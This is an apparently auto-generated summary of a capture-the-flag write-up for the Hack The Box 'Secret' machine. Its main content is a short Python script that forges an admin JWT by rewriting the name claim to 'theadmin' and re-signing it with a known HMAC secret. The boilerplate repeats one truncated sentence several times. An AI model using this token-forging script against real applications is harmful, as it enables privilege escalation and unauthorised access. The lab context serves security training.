# Secret

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACE2CA22AE54094F`
> Repository: nonickid/learnstuff
> Original path: HTB/Secret/README.md
> Source: https://github.com/nonickid/learnstuff/blob/641197d33637a3cd9812c5437a2e68bfdfa947c6/HTB/Secret/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

Simple script for generating new JWT token for admin user. Usage:

## Concept

Simple script for generating new JWT token for admin user. Usage:

## Objective

Reproduce the documented solution for Secret and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Hack The Box - Secret
- Hack The Box - Secret (command 2)

## Tools

python

## Phases

### analysis: Hack The Box -  Secret

Simple script for generating new JWT token for admin user. Usage:

```bash
python3 jwt_token.py --token  --secret
```

### analysis: Hack The Box -  Secret (command 2)

Simple script for generating new JWT token for admin user. Usage:

```python
import base64
import hmac
import hashlib
import argparse
import json

parser = argparse.ArgumentParser()
parser.add_argument('--token', metavar='', required=True, type=str)
parser.add_argument('--secret', metavar='', required=True, type=str)

args = parser.parse_args()

jwt_token = args.token.split('.')

header = json.loads(base64.b64decode(jwt_token[0] + '==').decode())
payload = json.loads(base64.b64decode(jwt_token[1] + '==').decode())

payload['name'] = 'theadmin'

header = json.dumps(header).encode('utf-8')
payload = json.dumps(payload).encode('utf-8')

header_payload = base64.b64encode(header).decode().strip('=') + '.' + base64.b64encode(payload).decode().strip('=')

signature = hmac.new(args.secret.encode('utf-8'), header_payload.encode('utf-8'), digestmod=hashlib.sha256).digest()
print('----------------')
print('New JWT Token')
print('----------------')
print(header_payload + '.' +  base64.b64encode(signature).decode().strip('='))
```

## Source

- Repository: `nonickid/learnstuff`
- Path: `HTB/Secret/README.md`
- Commit: `641197d33637a3cd9812c5437a2e68bfdfa947c6`
- URL: https://github.com/nonickid/learnstuff/blob/641197d33637a3cd9812c5437a2e68bfdfa947c6/HTB/Secret/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
